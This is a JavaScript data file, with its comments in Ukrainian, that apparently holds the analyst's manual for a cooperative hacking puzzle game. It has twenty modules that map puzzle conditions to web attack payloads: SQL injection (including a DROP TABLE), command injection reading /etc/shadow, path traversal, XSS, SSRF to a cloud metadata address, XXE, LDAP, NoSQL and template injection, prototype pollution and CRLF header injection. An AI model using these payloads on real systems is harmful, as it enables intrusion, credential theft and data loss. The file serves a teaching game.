// src/data/manualSections.js

/**
 * Мануал для аналітика - всі 20 модулів з правилами
 * Кожна секція містить:
 * - category: тип модуля
 * - title: заголовок
 * - color: колір для UI (Tailwind класи)
 * - content: JSX-подібна структура з правилами
 */

export const MANUAL_SECTIONS = [
  // ============================================
  // 1. URL ПАРАМЕТРИ
  // ============================================
  {
    category: 'url',
    title: 'МОДУЛЬ URL-ПАРАМЕТРИ',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'Хакер бачить повний URL. Твоє завдання — сказати, як його змінити.',
      'Якщо є admin=false → замінити на admin=true',
      'Якщо є role=user → замінити на role=admin',
      'Якщо є mode=guest/basic → замінити на mode=superuser/pro',
      'Якщо є access=limited → замінити на access=full/root',
      'Хакер має ввести ПОВНИЙ новий URL, не лише значення.'
    ]
  },

  // ============================================
  // 2. HTML КОМЕНТАР
  // ============================================
  {
    category: 'html',
    title: 'МОДУЛЬ HTML-КОМЕНТАР (ПАРОЛЬ)',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'Хакер бачить фрагмент HTML-коду з коментарем.',
      'Шукай у коментарі текст типу: "TODO: прибрати хардкод: ..."',
      'Усе, що йде після цього — пароль.',
      'Скажи хакеру ввести саме цей пароль.'
    ]
  },

  // ============================================
  // 3. COOKIE
  // ============================================
  {
    category: 'cookie',
    title: 'МОДУЛЬ COOKIE',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'Хакер бачить заголовок Set-Cookie.',
      'Якщо роль/доступ = user/basic/limited → потрібно admin/pro/root.',
      'Формат відповіді: role=admin, access=root і т.п.'
    ]
  },

  // ============================================
  // 4. SQL INJECTION
  // ============================================
  {
    category: 'sql-login',
    title: 'SQL INJECTION: ФОРМА ЛОГІНУ',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'Хакер бачить: BACKEND (MySQL/PostgreSQL/MSSQL) і SERVER ID.',
      {
        condition: "Якщо BACKEND = MySQL І SERVER ID містить літеру 'A':",
        payload: "admin' OR '1'='1'--"
      },
      {
        condition: 'Якщо BACKEND = PostgreSQL АБО остання цифра SERVER ID парна:',
        payload: "admin'--"
      },
      {
        condition: 'Якщо BACKEND = MSSQL І SERVER ID починається з цифри:',
        payload: "admin'; DROP TABLE users--"
      },
      {
        condition: 'Інакше:',
        payload: "' OR 1=1--"
      }
    ]
  },

  // ============================================
  // 5. COMMAND INJECTION
  // ============================================
  {
    category: 'cmd',
    title: 'COMMAND INJECTION: УТИЛІТА BACKUP',
    color: 'yellow-300',
    borderColor: 'yellow-700',
    rules: [
      'Запитай: OS, SHELL, PERMISSIONS.',
      {
        condition: 'Якщо OS = Linux І SHELL = Bash:',
        nested: [
          {
            condition: 'Якщо PERMISSIONS = Root:',
            payload: 'file.txt; cat /etc/shadow'
          },
          {
            condition: 'Якщо PERMISSIONS = Standard:',
            payload: 'file.txt && cat /home/*/flag.txt'
          }
        ]
      },
      {
        condition: 'Якщо OS = Windows:',
        payload: 'file.txt & type C:\\flag.txt'
      },
      {
        condition: 'Якщо SHELL = PowerShell:',
        payload: 'file.txt; Get-Content flag.txt'
      }
    ]
  },

  // ============================================
  // 6. PATH TRAVERSAL
  // ============================================
  {
    category: 'path',
    title: 'PATH TRAVERSAL: /etc/passwd або /etc/shadow',
    color: 'red-400',
    borderColor: 'red-700',
    rules: [
      'Запитай у хакера серійний номер.',
      'Літери = позиція в алфавіті (A=1, B=2, K=11 ...)',
      'Цифри = їх значення',
      'Сума = сума всіх символів.',
      'Далі:',
      {
        condition: 'Якщо сума парна:',
        payload: '../../../etc/passwd'
      },
      {
        condition: 'Якщо сума непарна:',
        payload: '../../../../etc/shadow'
      }
    ]
  },

  // ============================================
  // 7. XSS
  // ============================================
  {
    category: 'xss',
    title: 'XSS: ALERT(1)',
    color: 'yellow-300',
    borderColor: 'yellow-700',
    rules: [
      'Поле пошуку, параметр виводиться без екранування.',
      'Можливі payloadи:',
      {
        payload: '<script>alert(1)</script>'
      },
      {
        text: 'Або:',
        payload: '"><img src=x onerror=alert(1)>'
      }
    ]
  },

  // ============================================
  // 8. IDOR
  // ============================================
  {
    category: 'idor',
    title: 'IDOR: ЧУЖИЙ ПРОФІЛЬ',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'Хакер бачить URL типу /profile?id=5.',
      'Адмін зазвичай має id=1.',
      'Скажи хакеру змінити id на 1.',
      'Він вводить повний новий URL.'
    ]
  },

  // ============================================
  // 9. JWT
  // ============================================
  {
    category: 'jwt',
    title: 'JWT: ПІДМІНА РОЛІ',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'Хакер бачить payload з "role":"user".',
      'Поясни, що потрібно замінити role=user на role=admin.',
      'У грі достатньо, щоб у введенні було role і admin.'
    ]
  },

  // ============================================
  // 10. FILE INCLUDE
  // ============================================
  {
    category: 'file',
    title: 'FILE INCLUDE: config.php',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'Є параметр file=, треба дістатися до config.php.',
      'Типові варіанти:',
      { payload: '../../config.php' },
      { text: 'або', payload: '../backup/config.php' }
    ]
  },

  // ============================================
  // 11. CSRF TOKEN
  // ============================================
  {
    category: 'csrf',
    title: 'CSRF: ПІДМІНА ТОКЕНА',
    color: 'purple-400',
    borderColor: 'purple-700',
    rules: [
      'Хакер бачить CSRF token, його довжину та перший символ.',
      {
        condition: 'Якщо токен 32+ символи І починається з A-F (hex):',
        payload: 'csrf_token=00000000000000000000000000000000'
      },
      {
        condition: 'Якщо токен менше 16 символів:',
        payload: 'csrf_token=admin_bypass_2024'
      },
      {
        condition: 'Якщо токен тільки цифри:',
        payload: 'csrf_token=12345'
      },
      'Інакше просто видали параметр csrf_token.'
    ]
  },

  // ============================================
  // 12. SSRF
  // ============================================
  {
    category: 'ssrf',
    title: 'SSRF: ЗАПИТ ДО ВНУТРІШНІХ РЕСУРСІВ',
    color: 'orange-400',
    borderColor: 'orange-700',
    rules: [
      'Запитай: INTERNAL NETWORK, FIREWALL STATUS, PORT.',
      {
        condition: 'Якщо INTERNAL NETWORK = ENABLED:',
        payload: 'http://localhost/admin'
      },
      {
        condition: 'Якщо FIREWALL STATUS = DISABLED:',
        payload: 'http://127.0.0.1:[PORT]/flag'
      },
      {
        condition: 'Інакше:',
        payload: 'http://169.254.169.254/latest/meta-data/'
      }
    ]
  },

  // ============================================
  // 13. XXE
  // ============================================
  {
    category: 'xxe',
    title: 'XXE: XML EXTERNAL ENTITY',
    color: 'pink-400',
    borderColor: 'pink-700',
    rules: [
      'Запитай: PARSER VERSION і VALIDATION.',
      {
        condition: 'Якщо VERSION < 2.0 І VALIDATION = disabled:',
        payload: '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
      },
      {
        condition: 'Інакше:',
        payload: '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/resource=flag.txt">]>'
      },
      'Потім додати &xxe; у XML.'
    ]
  },

  // ============================================
  // 14. LDAP INJECTION
  // ============================================
  {
    category: 'ldap',
    title: 'LDAP INJECTION: КОРПОРАТИВНА ДИРЕКТОРІЯ',
    color: 'cyan-400',
    borderColor: 'cyan-700',
    rules: [
      'Запитай: DIRECTORY TYPE.',
      {
        condition: 'Якщо Active Directory:',
        payload: '*)(objectClass=*'
      },
      {
        condition: 'Якщо OpenLDAP:',
        payload: 'admin)(&(password=*'
      },
      {
        text: 'або',
        payload: '*)(cn=admin'
      }
    ]
  },

  // ============================================
  // 15. NoSQL INJECTION
  // ============================================
  {
    category: 'nosql',
    title: 'NoSQL INJECTION: MongoDB',
    color: 'lime-400',
    borderColor: 'lime-700',
    rules: [
      'Запитай: чи приймає JSON.',
      {
        condition: 'Якщо приймає JSON:',
        payload: '{"$gt": ""} або {"$ne": "wrongpass"}'
      },
      {
        condition: 'Якщо звичайний текст:',
        payload: "admin'||'1'=='1"
      }
    ]
  },

  // ============================================
  // 16. SSTI
  // ============================================
  {
    category: 'ssti',
    title: 'SSTI: TEMPLATE INJECTION',
    color: 'rose-400',
    borderColor: 'rose-700',
    rules: [
      'Запитай: TEMPLATE ENGINE.',
      {
        condition: 'Якщо Jinja2 (Python):',
        text: 'Спочатку тест: {{7*7}}',
        extra: 'Якщо працює, використай config або os для RCE'
      },
      {
        condition: 'Якщо Twig (PHP):',
        payload: '{{_self.env...}}'
      },
      {
        condition: 'Якщо Freemarker (Java):',
        payload: '${"...Execute"?new()("cat flag.txt")}'
      }
    ]
  },

  // ============================================
  // 17. MASS ASSIGNMENT
  // ============================================
  {
    category: 'mass-assign',
    title: 'MASS ASSIGNMENT: ДОДАТКОВІ ПОЛЯ',
    color: 'teal-400',
    borderColor: 'teal-700',
    rules: [
      'Хакер бачить JSON-відповідь сервера з полями.',
      {
        condition: 'Якщо є "role":"user" →',
        payload: 'role=admin'
      },
      {
        condition: 'Якщо є "isAdmin":false →',
        payload: 'isAdmin=true'
      },
      {
        condition: 'Якщо є "permissions":[] →',
        payload: 'permissions=["admin"]'
      }
    ]
  },

  // ============================================
  // 18. PROTOTYPE POLLUTION
  // ============================================
  {
    category: 'proto',
    title: 'PROTOTYPE POLLUTION: JavaScript',
    color: 'violet-400',
    borderColor: 'violet-700',
    rules: [
      'Для будь-якого фреймворку:',
      {
        payload: '{"__proto__": {"isAdmin": true}}'
      },
      {
        text: 'Або через constructor:',
        payload: '{"constructor": {"prototype": {"isAdmin": true}}}'
      }
    ]
  },

  // ============================================
  // 19. RATE LIMIT BYPASS
  // ============================================
  {
    category: 'rate-limit',
    title: 'RATE LIMIT BYPASS: ОБХІД ОБМЕЖЕНЬ',
    color: 'sky-400',
    borderColor: 'sky-700',
    rules: [
      'Запитай: чи підтримується X-Forwarded-For.',
      {
        condition: 'Якщо так:',
        payload: 'X-Forwarded-For: 1.2.3.4',
        extra: '(змінюй IP кожен раз)'
      },
      {
        condition: 'Інакше спробуй:',
        payload: 'X-Originating-IP: 5.6.7.8',
        extra: 'або зміни User-Agent'
      }
    ]
  },

  // ============================================
  // 20. HTTP HEADER INJECTION
  // ============================================
  {
    category: 'header-inject',
    title: 'HTTP HEADER INJECTION',
    color: 'amber-400',
    borderColor: 'amber-700',
    rules: [
      'Запитай: SERVER TYPE, WAF.',
      {
        condition: 'Якщо WAF = ENABLED:',
        payload: '/home%0aSet-Cookie:admin=true',
        extra: '(тільки \\n)'
      },
      {
        condition: 'Інакше CRLF injection:',
        payload: '/home%0d%0aSet-Cookie:%20admin=true'
      }
    ]
  }
];

/**
 * Отримати секцію мануалу за категорією
 * @param {string} category - категорія модуля
 * @returns {object|null} - секція мануалу або null
 */
export function getManualSection(category) {
  return MANUAL_SECTIONS.find(section => section.category === category) || null;
}

/**
 * Отримати всі секції мануалу
 * @returns {Array} - всі секції
 */
export function getAllManualSections() {
  return MANUAL_SECTIONS;
}